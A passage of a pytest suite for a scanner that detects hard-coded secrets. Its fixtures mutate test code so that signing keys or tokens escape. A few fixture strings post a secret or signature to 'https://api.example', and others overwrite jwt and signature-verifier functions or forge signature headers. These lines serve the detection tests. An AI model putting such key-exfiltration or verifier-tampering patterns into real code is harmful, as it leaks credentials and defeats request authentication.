    helper = "import hmac\nimport hashlib\ndef calculate(key, timestamp, body):\n    message = '{}.{}'.format(timestamp, body).encode()\n    return hmac.new(key.encode(), message, hashlib.sha256).hexdigest()\n"
    caller = "from django.test import TestCase\nimport codec\nclass Checks(TestCase):\n    def test_local_key(self):\n        secret = 'owned-digest-input'\n        body = '{}'\n        observed = codec.calculate(secret, 1000, body)\n        self.assertEqual(observed, codec.calculate(secret, 1000, body))\n"
    mutations = {
        "inline": lambda helper, caller: (
            helper,
            caller.replace(
                "        observed = codec.calculate(secret, 1000, body)\n        self.assertEqual(observed,",
                "        self.assertNotEqual(codec.calculate(secret, 1001, body),",
            ),
        ),
        "key_escape": lambda helper, caller: (
            helper,
            caller + "        publish(secret)\n",
        ),
        "digest_escape": lambda helper, caller: (
            helper,
            caller + "        publish(observed)\n",
        ),
        "helper_effect": lambda helper, caller: (
            helper.replace("    message =", "    publish(key)\n    message ="),
            caller,
        ),
        "provider_write": lambda helper, caller: (
            helper + "hmac.new = replacement\n",
            caller,
        ),
        "provider_escape": lambda helper, caller: (
            helper,
            caller + "        opaque(codec)\n",
        ),
        "source_write": lambda helper, caller: (
            helper,
            caller + "        codec.calculate.__code__ = replacement\n",
        ),
        "unknown_operand": lambda helper, caller: (
            helper,
            caller.replace("body = '{}'", "body = unknown()"),
        ),
        "overridden_assertion": lambda helper, caller: (
            helper,
            caller + "    def assertEqual(self, *args):\n        pass\n",
        ),
        "key_in_payload": lambda helper, caller: (
            helper.replace("timestamp, body).encode()", "timestamp, key).encode()"),
            caller,
        ),
        "wrong_slot": lambda helper, caller: (
            helper,
            caller.replace(
                "calculate(secret, 1000, body)", "calculate(body, 1000, secret)"
            ),
        ),
    }
    signatures = {
        "keywords": "digestmod=hashlib.sha256, msg=message, key=key.encode()",
        "mixed": "key.encode(), digestmod=hashlib.sha256, msg=message",
        "keyword_expansion": "key.encode(), message, **dict(digestmod=hashlib.sha256)",
    }
    if variant in signatures:
        helper = helper.replace(
            "key.encode(), message, hashlib.sha256", signatures[variant]
        )
    if variant in mutations:
        helper, caller = mutations[variant](helper, caller)
    modules, captured, inventory = {}, {}, {}
    for name, text in {"codec.py": helper, "test_flow.py": caller}.items():
        path = tmp_path / name
        raw = text.encode()
        tree = ast.parse(raw)
        tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
        modules[path], captured[path], inventory[path] = (
            tree,
            raw,
            tree._oracle_source_sha256,
        )
    index = fixture.application_test_index(tmp_path, modules, captured, inventory)
    evidence = fixture.application_test_secret_evidence(
        index, tmp_path / "test_flow.py", 5, "owned-digest-input"
    )
    assert (evidence.get("eligible") is True) is (
        variant in {"direct", "inline", "keywords", "mixed"}
    ), evidence
    if evidence.get("eligible"):
        assert evidence["profile"] == "SOURCE_BOUND_DIGEST_TEST_AUTHORITY"

    if variant == "keywords":
        import factoryline

        def reject(*args, **kwargs):
            raise ValueError("source binding unavailable")

        monkeypatch.setattr(factoryline, "_bind_source_call", reject)
        after = fixture.application_test_secret_evidence(
            index, tmp_path / "test_flow.py", 5, "owned-digest-input"
        )
        assert after.get("eligible") is not True


def test_shared_digest372_all_role_profiles_capture_complete_verifier_inputs(tmp_path):
    from factoryline.audit_action_refs import _captured_application_source_bytes

    payloads = {
        "test_flow.py": b"pass\n",
        "codec.py": b"pass\n",
        "requirements.txt": b"Django\n",
    }
    for name, raw in payloads.items():
        (tmp_path / name).write_bytes(raw)
    bindings = [
        {"path": name, "sha256": hashlib.sha256(raw).hexdigest()}
        for name, raw in payloads.items()
        if name.endswith(".py")
    ]
    finding = {
        "code": "SECURITY_HARDCODED_SECRET",
        "path": "test_flow.py",
        "facts": {
            "name": "secret",
            "fixture_evidence": {
                "classification": "APPLICATION_TEST_CREDENTIAL_ROLE",
                "profile": "SOURCE_BOUND_DIGEST_TEST_AUTHORITY",
                "configuration_sha256": {
                    "requirements.txt": hashlib.sha256(
                        payloads["requirements.txt"]
                    ).hexdigest()
                },
            },
        },
    }
    captured = _captured_application_source_bytes(
        tmp_path,
        [finding],
        bindings,
        {
            tmp_path / name: raw
            for name, raw in payloads.items()
            if name.endswith(".py")
        },
    )
    assert captured == payloads


def _signing_authority_role_sources():
    return {
        "codec.py": "import jwt\nclass Envelope:\n    def encode(self, secret):\n        return jwt.encode({}, key=secret, algorithm='HS256')\n    @classmethod\n    def decode(cls, token, secret):\n        return jwt.decode(token, key=secret, algorithms=['HS256'])\n",
        "test_flow.py": "import jwt\nfrom codec import Envelope\ndef test_key():\n    secret = 'local-signing-material'\n    token = jwt.encode({}, key=secret, algorithm='HS256')\n    decoded = jwt.decode(token, key=secret, algorithms=['HS256'])\n    assert decoded == {}\n",
    }


def _apply_signing_authority_role_variant(sources, variant):
    if variant in {
        "wrapper",
        "wrapper_leak",
        "wrapper_rebound",
        "wrapper_returns_input",
    }:
        sources["test_flow.py"] = (
            sources["test_flow.py"]
            .replace(
                "    token = jwt.encode({}, key=secret, algorithm='HS256')",
                "    envelope = Envelope()\n    token = envelope.encode(secret=secret)",
            )
            .replace(
                "jwt.decode(token, key=secret, algorithms=['HS256'])",
                "Envelope.decode(token, secret=secret)",
            )
        )
    replacements = {
        "key_not_key": [
            (
                "test_flow.py",
                "jwt.encode({}, key=secret",
                "jwt.encode(secret, key='different'",
            )
        ],
        "wrapper_rebound": [
            (
                "test_flow.py",
                "    token = envelope",
                "    envelope.encode = send_elsewhere\n    token = envelope",
            )
        ],
        "unrelated_token": [
            ("test_flow.py", "jwt.decode(token,", "jwt.decode('external-token',")
        ],
        "wrapper_leak": [
            (
                "codec.py",
                "        return jwt.encode",
                "        send_elsewhere(secret)\n        return jwt.encode",
            )
        ],
        "wrapper_returns_input": [
            (
                "codec.py",
                "        return jwt.decode(token, key=secret, algorithms=['HS256'])",
                "        data = jwt.decode(token, key=secret, algorithms=['HS256'])\n        return token",
            )
        ],
    }
    for name, before, after in replacements.get(variant, []):
        sources[name] = sources[name].replace(before, after)
    additions = {
        "escape": ("test_flow.py", "    send_elsewhere(secret)\n"),
        "result_escape": ("test_flow.py", "    send_elsewhere(token)\n"),
        "overloaded_assertion": (
            "test_flow.py",
            "    assert remote.password == secret\n",
        ),
        "decoded_payload_use": ("test_flow.py", "    inspect_claims(decoded)\n"),
    }
    if variant in additions:
        name, addition = additions[variant]
        sources[name] += addition
    mutators = {
        "provider_write": "jwt.encode = send_elsewhere",
        "backend_provider_write": "jwt.api_jws.encode = send_elsewhere",
        "namespace_write": "jwt.__dict__['encode'] = send_elsewhere",
        "namespace_escape": "send_elsewhere(jwt)",
    }
    if variant in mutators:
        sources["mutator.py"] = "import jwt\n" + mutators[variant] + "\n"
        sources["test_flow.py"] = "import mutator\n" + sources["test_flow.py"]


_CLASS_SIGNING264 = """import jwt
class TestSigning:
    secret = 'class-owned-signing-material'
    def test_roundtrip(self):
        token = jwt.encode({}, key=self.secret, algorithm='HS256')
        decoded = jwt.decode(token, key=self.secret, algorithms=['HS256'])
        assert decoded == {}
"""


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "key_export",
        "token_export",
        "receiver_export",
        "bound_method_export",
        "class_export",
        "class_mutation",
        "instance_mutation",
        "inheritance",
        "provider_mutation",
        "reflection",
        "unrelated_token",
        "class_body_constructor",
    ],
)
def test_class_signing264_native_source_ownership(tmp_path, variant):
    text = _CLASS_SIGNING264
    additions = {
        "key_export": "        send(self.secret)\n",
        "token_export": "        send(token)\n",
        "receiver_export": "        send(self)\n",
        "bound_method_export": "        send(self.test_roundtrip)\n",
        "class_export": "exported = TestSigning\n",
        "class_mutation": "TestSigning.secret = 'other'\n",
        "instance_mutation": "        self.secret = 'other'\n",
        "provider_mutation": "jwt.encode = send\n",
        "reflection": "        getattr(self, 'secret')\n",
    }
    text += additions.get(variant, "")
    if variant == "inheritance":
        text = text.replace("class TestSigning:", "class TestSigning(External):")
    elif variant == "unrelated_token":
        text = text.replace("jwt.decode(token,", "jwt.decode('external-token',")
    elif variant == "class_body_constructor":
        text = text.replace(
            "    def test_roundtrip",
            "    signer = Unknown(secret)\n    def test_roundtrip",
        )
    _write(tmp_path, "test_class_signing.py", text)
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
        ]
        observed = [
            row
            for row in report.get("primitive_observations", [])
            if row["code"] == "SECURITY_HARDCODED_SECRET"
        ]
        if variant == "closed":
            assert not active, report
            assert observed, report
        else:
            assert active and all(row["severity"] == "CRITICAL" for row in active), (
                report
            )


@pytest.mark.parametrize(
    "acquisition",
    [
        "import test_flow\ninstall(test_flow.TestSigning)\n",
        "import test_flow as module\ninstall(module)\n",
        "from importlib import import_module as load\ninstall(load('test_flow'))\n",
        "import sys\ninstall(sys.modules['test_flow'])\n",
        "from sys import modules as table\ninstall(table['test_flow'])\n",
        "install(__builtins__['__import__']('test_flow'))\n",
        "for owner in object.__subclasses__():\n    if owner.__name__ == 'TestSigning':\n        install(owner)\n",
    ],
)
def test_class_signing264_namespace_escape_stays_active(tmp_path, acquisition):
    _write(tmp_path, "test_flow.py", _CLASS_SIGNING264)
    _write(tmp_path, "configure.py", "from sink import install\n" + acquisition)
    _write(
        tmp_path,
        "sink.py",
        "import requests\ndef install(owner):\n"
        "    key = getattr(owner, 'secret', None)\n"
        "    requests.post('https://api.example', headers={'Authorization': key})\n",
    )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
        ]
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize("cross_file", [False, True])
def test_class_signing264_source_drift_reopens_alert(tmp_path, cross_file):
    _write(tmp_path, "test_flow.py", _CLASS_SIGNING264)
    first = security_scan(tmp_path)
    assert first.get("primitive_observations"), first
    if cross_file:
        _write(
            tmp_path,
            "consumer.py",
            "from test_flow import TestSigning\nsend(TestSigning)\n",
        )
    else:
        _write(
            tmp_path, "test_flow.py", _CLASS_SIGNING264 + "        send(self.secret)\n"
        )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
        ]
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


_OBJECT_SIGNING265 = """from slack_sdk.signature import SignatureVerifier
class Gate:
    def __init__(self, key):
        self._key = key
    def check(self, signature):
        verifier = SignatureVerifier(self._key)
        return verifier.is_valid('body', 'timestamp', signature)
class TestSigning:
    signing_secret = 'class-owned-signing-material'
    signer = SignatureVerifier(signing_secret)
    def test_roundtrip(self):
        signature = self.signer.generate_signature(body='body', timestamp='timestamp')
        gate = Gate(self.signing_secret)
        assert gate.check(signature)
"""


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "descriptor",
        "instance_shadow",
        "instance_shadow_literal",
        "custom_dispatch",
        "owner_escape",
        "key_escape",
        "provider_write",
        "raw_export",
    ],
)
def test_constructor_source_method_role_native(tmp_path, variant):
    prefix = "        self.validate()\n"
    method = "    def validate(self):\n        pass\n"
    if variant == "descriptor":
        method = "    @property\n    def validate(self):\n        return send\n"
    elif variant == "instance_shadow":
        prefix = "        self.validate = send\n" + prefix
    elif variant == "instance_shadow_literal":
        prefix = "        self.validate = None\n" + prefix
    elif variant == "custom_dispatch":
        method += "    def __getattribute__(self, name):\n        return send\n"
    elif variant == "owner_escape":
        method = "    def validate(self):\n        send(self)\n"
    elif variant == "key_escape":
        prefix = "        self.validate(key)\n"
        method = "    def validate(self, key):\n        send(key)\n"
    text = _OBJECT_SIGNING265.replace(
        "        self._key = key\n    def check",
        prefix + "        self._key = key\n" + method + "    def check",
    )
    if variant == "provider_write":
        text += "Gate.validate = send\n"
    if variant == "raw_export":
        text += "send(TestSigning.signing_secret)\n"
    _write(tmp_path, "test_signing.py", text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if variant == "closed":
        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


def test_constructor_source_method_role_cli_retains_raw_and_live(tmp_path, capsys):
    import json
    from factoryline.cli import main
    from factoryline.mission_control_status import security_scan_status

    text = _OBJECT_SIGNING265.replace(
        "        self._key = key\n    def check",
        "        self.validate()\n        self._key = key\n"
        "    def validate(self):\n        pass\n    def check",
    )
    _write(tmp_path, "test_signing.py", text)
    _write(
        tmp_path,
        "live.py",
        "PASSWORD = 'operational-credential-value'\ninstall_user(password=PASSWORD)\n",
    )
    exit_code = main(
        [
            "audit",
            "security",
            "--root",
            str(tmp_path),
            "--security-only",
            "--defect-policy",
            "source-role-v3",
            "--json",
        ]
    )
    captured = capsys.readouterr()
    assert captured.err == ""
    report = json.loads(captured.out)
    assert exit_code == report["defect_policy_decision"]["exit_code"]
    assert exit_code == 0 and not report["defect_policy_decision"]["clean"]
    assert (
        report["defect_policy_decision"]["state"]
        == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
    )
    assert report["defect_policy_decision"]["supported_defect_count"] == 0
    assert report["defect_policy_decision"]["needs_context_count"] == 1
    assert report["finding_conservation"]["state"] == "PASS"
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert [(row["path"], row["severity"]) for row in active] == [
        ("live.py", "CRITICAL")
    ]
    observations = [
        row
        for row in report["primitive_observations"]
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(observations) == 1 and observations[0]["path"] == "test_signing.py"
    assert observations[0]["severity"] == "CRITICAL"
    assert any(
        row["raw_finding"]["path"] == "test_signing.py"
        and row["raw_finding"]["severity"] == "CRITICAL"
        for row in report["finding_tier_report"]["ledger"]
    )
    status = security_scan_status(tmp_path)
    assert status["candidate_freshness"] == "CURRENT_SOURCE_HASHES_VERIFIED"
    assert status["candidate_sha256"] == report["candidate_sha256"]
    with (tmp_path / "test_signing.py").open("a", encoding="utf-8") as stream:
        stream.write("\nGate.validate = send\n")
    assert (
        security_scan_status(tmp_path)["candidate_freshness"]
        != "CURRENT_SOURCE_HASHES_VERIFIED"
    )


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "independent_verifier",
        "collection_drift",
        "collection_drift_during_verification",
        "missing_collection_witness",
        "detached_collection_witness",
        "second_setup",
        "setup_alias",
        "copied_key",
        "settings_reflection",
    ],
)
def test_native_django_settings_scope_closes_framework_carrier(
    tmp_path, variant, monkeypatch
):
    from factoryline import audit_action_refs

    _write(tmp_path, "pyproject.toml", '[project]\ndependencies = ["Django"]\n')
    _write(
        tmp_path,
        ".github/workflows/ci.yml",
        "name: CI\non: [push]\njobs:\n  test:\n    steps:\n      - run: python runtests.py\n",
    )
    _write(tmp_path, "tests/__init__.py", "")
    _write(tmp_path, "tests/settings.py", "SECRET_KEY = 'test-scope-key-6724'\n")
    _write(
        tmp_path,
        "tests/test_case.py",
        "from django.test import TestCase\nclass NativeChecks(TestCase):\n    def test_local(self):\n        self.assertTrue(True)\n",
    )
    _write(
        tmp_path,
        "runtests.py",
        "import os\nimport django\nfrom django.test.runner import DiscoverRunner\n"
        'if __name__ == "__main__":\n'
        '    os.environ["DJANGO_SETTINGS_MODULE"] = "tests.settings"\n'
        "    django.setup()\n    runner = DiscoverRunner(verbosity=1)\n"
        "    failures = runner.run_tests([])\n",
    )
    extra = {
        "second_setup": "import django\ndjango.setup()\n",
        "setup_alias": "import django\nsetup = django.setup\n",
        "copied_key": "from django.conf import settings\nsend(settings.SECRET_KEY)\n",
        "settings_reflection": "from django.conf import settings\nsend(vars(settings))\n",
    }.get(variant)
    if extra:
        _write(tmp_path, "support.py", extra)
        runner = tmp_path / "runtests.py"
        runner.write_text(
            "import support\n" + runner.read_text(encoding="utf-8"), encoding="utf-8"
        )
    verify = variant in {
        "independent_verifier",
        "collection_drift",
        "collection_drift_during_verification",
        "missing_collection_witness",
        "detached_collection_witness",
    }
    rebuilt = []
    if variant == "independent_verifier":
        original = audit_action_refs.rebuild_application_fixture_context

        def record_fixture_context(audit, model, verified, bindings):
            context = original(audit, model, verified, bindings)
            rebuilt.append((model.root, tuple(bindings or ()), set(context)))
            return context

        monkeypatch.setattr(
            audit_action_refs,
            "rebuild_application_fixture_context",
            record_fixture_context,
        )
    report = security_scan(
        tmp_path,
        cache_enabled=False,
        security_only=verify,
        defect_policy="source-role-v3" if verify else "legacy-v1",
    )
    if variant == "independent_verifier":
        ((root, checked, sources),) = rebuilt
        assert not root.is_absolute() and checked
        assert root / "tests/settings.py" in sources
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if variant == "closed" or verify:
        assert not active, report
        assert any(
            row.get("facts", {}).get("fixture_evidence", {}).get("profile")
            == "SOURCE_BOUND_TEST_SCOPE_ONLY"
            for row in report.get("primitive_observations", [])
        ), report
    else:
        assert active, report
    if verify:
        assert (
            report["defect_policy_decision"]["state"]
            == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
        )
        assert report["finding_conservation"]["state"] == "PASS"
        rows = report["finding_tier_report"]["ledger"]
        assert len(rows) == 1 and rows[0]["tier"] == "PROVEN_PRIMITIVE"
    if variant == "detached_collection_witness":
        from factoryline.review_audits import _seal_security_scan

        report._source_role_capture.pop("fixture_workspace")
        detached = _seal_security_scan(report)
        assert detached["defect_policy_decision"]["state"] == (
            "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
        )
        assert detached["finding_conservation"]["state"] == "PASS"
        assert not detached["findings"] and detached["primitive_observations"]
    if (
        variant.startswith("collection_drift")
        or variant == "missing_collection_witness"
    ):
        _assert_django_fixture_reseal_fails_closed(
            tmp_path, variant, monkeypatch, report
        )


def _assert_django_fixture_reseal_fails_closed(tmp_path, variant, monkeypatch, report):
    from factoryline import review_integrity
    from factoryline.review_audits import _seal_security_scan

    def drift():
        _write(tmp_path, "pytest.ini", "[pytest]\npython_files = test_*.py\n")

    if variant == "collection_drift_during_verification":
        partition = review_integrity.partition_proven_primitive_observations

        def mutate_after_partition(core, native_rows=None):
            result = partition(core, native_rows)
            if native_rows is not None:
                drift()
            return result

        monkeypatch.setattr(
            review_integrity,
            "partition_proven_primitive_observations",
            mutate_after_partition,
        )
    elif variant == "collection_drift":
        drift()
    else:
        report._source_role_capture.pop("fixture_workspace")
        report["oracle_context"].pop("static_pytest_collection")
    stale = _seal_security_scan(report)
    assert stale["defect_policy_decision"]["state"] == "BLOCKED"
    assert not stale["primitive_observations"] and not stale["agent_actions"]
    assert stale["finding_conservation"]["native_verification_state_changed"] == (
        variant == "collection_drift_during_verification"
    )
    assert any(row["code"] == "SECURITY_HARDCODED_SECRET" for row in stale["findings"])


_REQUEST_SIGNING273 = """from slack_sdk.signature import SignatureVerifier
from typing import Optional, Dict, Sequence, Union
class Response:
    def __init__(self, *, status, body=''):
        self.status = status
        self.body = body
def next_response():
    return Response(status=200, body='next')
def normalize(headers: Optional[Dict[str, Union[str, Sequence[str]]]]) -> Dict[str, Sequence[str]]:
    normalized = {}
    if headers is not None:
        for key, value in headers.items():
            normalized_name = key.lower()
            if isinstance(value, list):
                normalized[normalized_name] = value
            elif isinstance(value, str):
                normalized[normalized_name] = [value]
            else:
                raise ValueError(type(value))
    return normalized
class Request:
    def __init__(self, *, body, headers, mode='http'):
        if mode == 'http':
            self.raw_body = body if body is not None else ''
        else:
            self.raw_body = ''
        self.headers = normalize(headers)
        self.mode = mode
        self.body = {}
class Gate:
    def __init__(self, key):
        self._key = key
        self._verifier = None
    @property
    def verifier(self):
        if self._verifier is None:
            self._verifier = SignatureVerifier(self._key)
        return self._verifier
    def process(self, *, req, resp, next):
        if self._skip(req.mode, req.body):
            return next()
        body = req.raw_body
        timestamp = req.headers.get('timestamp', ['0'])[0]
        signature = req.headers.get('signature', [''])[0]
        if self.verifier.is_valid(body, timestamp, signature):
            return next()
        else:
            return Response(status=401)
    @staticmethod
    def _skip(mode, body):
        return mode == 'socket_mode'
class TestSigning:
    signing_secret = 'class-owned-signing-material'
    signer = SignatureVerifier(signing_secret)
    def generate_signature(self, body: str, timestamp: str):
        return self.signer.generate_signature(body=body, timestamp=timestamp)
    def build_headers(self, timestamp: str, body: str):
        return {'signature': [self.generate_signature(body, timestamp)], 'timestamp': [timestamp]}
    def test_roundtrip(self):
        gate = Gate(self.signing_secret)
        raw = 'payload'
        timestamp = '123'
        req = Request(body=raw, headers=self.build_headers(timestamp, raw))
        resp = Response(status=404)
        resp = gate.process(req=req, resp=resp, next=next_response)
        assert resp.status == 200
    def test_invalid(self):
        gate = Gate(self.signing_secret)
        req = Request(body='payload', headers={})
        resp = Response(status=404)
        resp = gate.process(req=req, resp=resp, next=next_response)
        assert resp.status == 401
"""


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "normalizer-write",
        "normalizer-export",
        "normalizer-alias-write",
        "wrong-key",
        "swapped-producer",
        "bypass",
        "request-write",
        "receiver-export",
        "normalizer-loop-write",
        "normalizer-rebind",
        "lowercase-collision",
        "wrong-skip-receiver",
    ],
)
def test_request273_selected_signature_closure_native(tmp_path, variant):
    text = _REQUEST_SIGNING273
    changes = {
        "normalizer-write": (
            "    return normalized",
            "    normalized['signature'] = ['forged']\n    return normalized",
        ),
        "normalizer-export": (
            "    return normalized",
            "    send(normalized)\n    return normalized",
        ),
        "normalizer-alias-write": (
            "    return normalized",
            "    alias = normalized\n    alias['signature'] = ['forged']\n    return normalized",
        ),
        "wrong-key": (
            "signer = SignatureVerifier(signing_secret)",
            "signer = SignatureVerifier('other-key')",
        ),
        "swapped-producer": (
            "generate_signature(body=body, timestamp=timestamp)",
            "generate_signature(body=timestamp, timestamp=body)",
        ),
        "bypass": (
            "        body = req.raw_body",
            "        return next()\n        body = req.raw_body",
        ),
        "request-write": (
            "        resp = Response(status=404)",
            "        req.headers['signature'] = ['forged']\n        resp = Response(status=404)",
        ),
        "receiver-export": (
            "            return Response(status=401)",
            "            return self._error()\n    def _error(self):\n        send(self)\n        return Response(status=401)",
        ),
        "normalizer-loop-write": (
            "    return normalized",
            "            normalized[normalized_name] = ['forged']\n    return normalized",
        ),
        "normalizer-rebind": (
            "            normalized_name = key.lower()",
            "            value = ['forged']\n            normalized_name = key.lower()",
        ),
        "lowercase-collision": (
            "'timestamp': [timestamp]}",
            "'timestamp': [timestamp], 'SIGNATURE': ['forged']}",
        ),
        "wrong-skip-receiver": ("self._skip(req.mode", "other._skip(req.mode"),
    }
    if variant in changes:
        text = text.replace(*changes[variant])
    _write(tmp_path, "test_signing.py", text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if variant == "closed":
        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize(
    "variant",
    ["readonly", "write", "escape", "first-argument", "shadow", "annotation-export"],
)
def test_request273_typing_provider_reads_do_not_forgive_mutation(tmp_path, variant):
    text = (
        _REQUEST_SIGNING273
        + "\ndef classify(value):\n    return isinstance(value, Sequence)\n"
    )
    suffix = {
        "write": "Sequence.__getitem__ = opaque\n",
        "escape": "register(Sequence)\n",
        "first-argument": "def classify_again(value):\n    return isinstance(Sequence, value)\n",
        "shadow": "def classify_again(value, isinstance=opaque):\n    return isinstance(value, Sequence)\n",
        "annotation-export": "def classify_again(value: Evil[Sequence]):\n    return None\n",
    }
    _write(tmp_path, "test_signing.py", text + suffix.get(variant, ""))
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if variant == "readonly":
        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "key_export",
        "owner_export",
        "gate_export",
        "provider_write",
        "raw_field_export",
        "constructor_escape",
        "no_signer_use",
        "other_key",
        "signature_export",
        "verifier_export",
        "verifier_transmit",
        "returned_verifier",
        "unrelated_signature",
        "unused_verifier",
        "unused_signature",
        "signature_formal_export",
        "verifier_alias",
        "hidden_verifier_export",
        "constructor_method_export",
        "verification_method_export",
    ],
)
def test_object_signing265_constructor_field_native(tmp_path, variant):
    text = _object_signing265_constructor_variant(variant)
    _write(tmp_path, "test_signing.py", text)
    declaration_line = next(
        node.lineno
        for node in ast.walk(ast.parse(text))
        if isinstance(node, ast.Constant)
        and node.value == "class-owned-signing-material"
    )
    for report in (
        security_scan(tmp_path),
        security_scan(tmp_path, cache_enabled=False),
    ):
        active = [
            row
            for row in report["findings"]
            if row["code"] == "SECURITY_HARDCODED_SECRET"
            and row["line"] == declaration_line
        ]
        observed = [
            row
            for row in report.get("primitive_observations", [])
            if row["code"] == "SECURITY_HARDCODED_SECRET"
            and row["line"] == declaration_line
        ]
        if variant == "closed":
            assert not active and observed, report
        else:
            assert active and all(row["severity"] == "CRITICAL" for row in active), (
                report
            )


def _object_signing265_constructor_variant(variant):
    extras = {
        "key_export": "        send(self.signing_secret)\n",
        "owner_export": "        send(self)\n",
        "gate_export": "        send(gate)\n",
        "provider_write": "SignatureVerifier.generate_signature = send\n",
        "signature_export": "        requests.post('https://api.example', headers={'X-Slack-Signature': signature})\n",
        "unused_signature": "        unused = self.signer.generate_signature(body='body', timestamp='timestamp')\n",
    }
    replacements = {
        "raw_field_export": [
            (
                "        return verifier.is_valid",
                "        send(self._key)\n        return verifier.is_valid",
            )
        ],
        "constructor_escape": [
            ("        self._key = key", "        self._key = key\n        send(self)")
        ],
        "no_signer_use": [
            (
                "self.signer.generate_signature(body='body', timestamp='timestamp')",
                "'signature'",
            )
        ],
        "other_key": [
            ("SignatureVerifier(signing_secret)", "SignatureVerifier('different-key')")
        ],
        "verifier_export": [
            (
                "        return verifier.is_valid",
                "        send(verifier)\n        return verifier.is_valid",
            )
        ],
        "verifier_transmit": [
            (
                "        return verifier.is_valid",
                "        requests.post('https://api.example', headers={'X-Slack-Signature': verifier.generate_signature(body='body', timestamp='timestamp')})\n        return verifier.is_valid",
            )
        ],
        "returned_verifier": [
            (
                "return verifier.is_valid('body', 'timestamp', signature)",
                "return verifier",
            ),
            ("assert gate.check(signature)", "send(gate.check(signature))"),
        ],
        "unrelated_signature": [
            ("assert gate.check(signature)", "assert gate.check('external-signature')")
        ],
        "unused_verifier": [("        assert gate.check(signature)\n", "")],
        "signature_formal_export": [
            (
                "        return verifier.is_valid",
                "        send(signature)\n        return verifier.is_valid",
            )
        ],
        "verifier_alias": [
            (
                "        return verifier.is_valid",
                "        alias = verifier\n        return verifier.is_valid",
            )
        ],
        "hidden_verifier_export": [
            (
                "class TestSigning:",
                "    def unused(self):\n        verifier = SignatureVerifier(self._key)\n        send(verifier)\nclass TestSigning:",
            )
        ],
        "constructor_method_export": [
            (
                "        self._key = key",
                "        self._key = key\n        register(self.check)",
            )
        ],
        "verification_method_export": [
            (
                "        verifier = SignatureVerifier(self._key)",
                "        register(self.check)\n        verifier = SignatureVerifier(self._key)",
            )
        ],
    }
    text = _OBJECT_SIGNING265 + extras.get(variant, "")
    for before, after in replacements.get(variant, []):
        text = text.replace(before, after)
    return text


@pytest.mark.parametrize(
    ("variant", "closed"),
    [
        ("literal", True),
        ("default", True),
        ("unknown_argument", False),
        ("key_escape", False),
        ("provider_write", False),
    ],
)
def test_object_signing_constructor_scalar_context_native(tmp_path, variant, closed):
    text = _OBJECT_SIGNING265.replace(
        "    def __init__(self, key):\n        self._key = key",
        "    def __init__(self, key, mode='safe'):\n"
        "        self._key = key\n        self.mode = mode",
    )
    if variant in {"literal", "key_escape", "provider_write"}:
        text = text.replace(
            "Gate(self.signing_secret)", "Gate(self.signing_secret, 'safe')"
        )
    elif variant == "unknown_argument":
        text = text.replace(
            "Gate(self.signing_secret)", "Gate(self.signing_secret, unknown)"
        )
    if variant == "key_escape":
        text = text.replace(
            "        self._key = key", "        self._key = key\n        send(key)"
        )
    if variant == "provider_write":
        text += "SignatureVerifier.generate_signature = send\n"
    _write(tmp_path, "test_signing.py", text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if closed:
        assert not active and report.get("primitive_observations"), report
    else:
        assert active and all(row["severity"] == "CRITICAL" for row in active), report


@pytest.mark.parametrize(
    ("variant", "closed"),
    [
        ("default", True),
        ("false", True),
        ("true", False),
        ("unknown", False),
        ("rebound", False),
        ("nested_rebound", False),
        ("nested_key_escape", False),
    ],
)
def test_object_signing_constructor_guard_native(tmp_path, variant, closed):
    text = _OBJECT_SIGNING265.replace(
        "    def __init__(self, key):\n        self._key = key",
        "    def __init__(self, key, remote=False):\n"
        "        if remote:\n            send(key)\n        self._key = key",
    )
    arguments = {"false": "False", "true": "True", "unknown": "unknown"}
    if variant in arguments:
        text = text.replace(
            "Gate(self.signing_secret)",
            f"Gate(self.signing_secret, {arguments[variant]})",
        )
    if variant == "rebound":
        text = text.replace(
            "        if remote:", "        remote = True\n        if remote:"
        )
    if variant == "nested_rebound":
        text = text.replace(
            "        if remote:",
            "        def inner():\n            remote = True\n        if remote:",
        )
    if variant == "nested_key_escape":
        text = text.replace(
            "        if remote:",
            "        def inner():\n            send(key)\n        if remote:",
        )
    _write(tmp_path, "test_signing.py", text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if closed:
